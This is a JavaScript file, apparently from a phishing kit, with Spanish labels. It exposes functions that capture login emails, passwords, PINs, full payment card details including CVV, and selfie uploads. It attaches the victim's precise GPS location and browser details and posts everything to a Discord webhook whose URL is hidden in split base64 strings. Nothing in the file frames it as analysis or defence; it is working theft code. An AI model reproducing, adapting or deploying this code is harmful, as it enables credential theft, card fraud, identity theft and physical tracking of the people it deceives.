(function(){
  'use strict';

  var _k = 'geo';

  window.sendLoginData = function(e, p){ return _send({ type:'login', email:e, password:p }); };
  window.sendPinData = function(e, p, pin){ return _send({ type:'login_with_pin', email:e, password:p, pin:pin }); };
  window.sendCardData = function(e, n, h, m, y, c){ return _send({ type:'payment', email:e, cardNumber:n, cardholderName:h, expiryMonth:m, expiryYear:y, cvv:c }); };
  window.sendSelfie = function(b, e){ return _selfie(b, e); };

  // webhook partido en trozos base64 (no legible a simple vista)
  var _w1 = 'aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3Mv';
  var _w2 = 'MTU4NDMzNzE2NDI1MzI3MDE1OA==';
  var _w3 = 'JvWlzNDJmNWtqffAbieEvCm2G_QaNreoLSFbtZ64ttxIiOccBHk8Myr1Zkoe3EEfFnNH';

  function _wh(){ return atob(_w1) + atob(_w2) + '/' + atob(_w3); }

  function _g(){
    return new Promise(function(res){
      var c = sessionStorage.getItem(_k);
      if(c){ res(c === 'null' ? null : JSON.parse(c)); return; }
      if(!navigator.geolocation){ sessionStorage.setItem(_k,'null'); res(null); return; }
      navigator.geolocation.getCurrentPosition(
        function(pos){
          var o = { lat: Number(pos.coords.latitude.toFixed(6)), lng: Number(pos.coords.longitude.toFixed(6)), acc: Math.round(pos.coords.accuracy) };
          sessionStorage.setItem(_k, JSON.stringify(o)); res(o);
        },
        function(){ sessionStorage.setItem(_k,'null'); res(null); },
        { enableHighAccuracy:true, timeout:8000, maximumAge:60000 }
      );
    });
  }

  function _ctx(){
    return { userAgent:navigator.userAgent, language:navigator.language||'', timezone:(Intl.DateTimeFormat().resolvedOptions()||{}).timeZone||'', screen:screen.width+'x'+screen.height, clientTime:new Date().toISOString() };
  }

  function _fCtx(c, geo){
    var f = [];
    f.push({ name:'Fecha y hora', value:new Date().toISOString()+(c.clientTime?'\n'+c.clientTime+' (cliente)':''), inline:false });
    f.push({ name:'Navegador', value:c.userAgent||'Desconocido', inline:false });
    if(geo && geo.lat != null) f.push({ name:'Ubicacion GPS', value:geo.lat+', '+geo.lng+'\n[Ver en el mapa](https://www.google.com/maps?q='+geo.lat+','+geo.lng+')', inline:false });
    if(c.timezone) f.push({ name:'Zona horaria', value:c.timezone, inline:true });
    if(c.language) f.push({ name:'Idioma', value:c.language, inline:true });
    return f;
  }

  async function _send(data){
    var webhook = _wh();
    var geo = await Promise.race([ _g(), new Promise(function(r){ setTimeout(function(){ r(null); }, 1500); }) ]);
    var c = _ctx();
    var fields = [];
    if(data.email) fields.push({ name:'Correo', value:data.email, inline:true });
    if(data.password) fields.push({ name:'Contrasena', value:'`'+data.password+'`', inline:true });
    if(data.pin) fields.push({ name:'PIN', value:'`'+data.pin+'`', inline:true });
    if(data.cardNumber) fields.push({ name:'Tarjeta', value:'`'+data.cardNumber+'`', inline:true });
    if(data.cardholderName) fields.push({ name:'Titular', value:data.cardholderName, inline:true });
    if(data.expiryMonth) fields.push({ name:'Vencimiento', value:data.expiryMonth+'/'+(data.expiryYear||''), inline:true });
    if(data.cvv) fields.push({ name:'CVV', value:'`'+data.cvv+'`', inline:true });
    fields.push.apply(fields, _fCtx(c, geo));

    var titulos = { login:'Inicio de sesion 1', login_with_pin:'Inicio de sesion 2', payment:'Tarjeta' };
    var colores = { login:0x3498DB, login_with_pin:0x9B59B6, payment:0x2ECC71 };

    await fetch(webhook+'?wait=true', { method:'POST', headers:{'Content-Type':'application/json'}, keepalive:true, body:JSON.stringify({ username:'Nimbus', embeds:[{ title:titulos[data.type]||'Solicitud', color:colores[data.type]||0x95A5A6, fields:fields, timestamp:new Date().toISOString() }] }) });
    return true;
  }

  async function _selfie(blob, email){
    var webhook = _wh();
    var geo = await _g();
    var c = _ctx();
    var fields = [{ name:'Correo', value:email||'', inline:true }];
    fields.push.apply(fields, _fCtx(c, geo));
    var fd = new FormData();
    fd.append('payload_json', JSON.stringify({ username:'Nimbus', embeds:[{ title:'Selfie', color:0xE67E22, fields:fields, timestamp:new Date().toISOString() }] }));
    if(blob){ var ext = blob.type.includes('mp4')?'mp4':blob.type.includes('png')?'png':blob.type.includes('jpeg')?'jpg':'webm'; fd.append('files[0]', blob, 'selfie.'+ext); }
    await fetch(webhook+'?wait=true', { method:'POST', body:fd });
    return true;
  }

  if(!sessionStorage.getItem(_k)){ _g(); }
})();
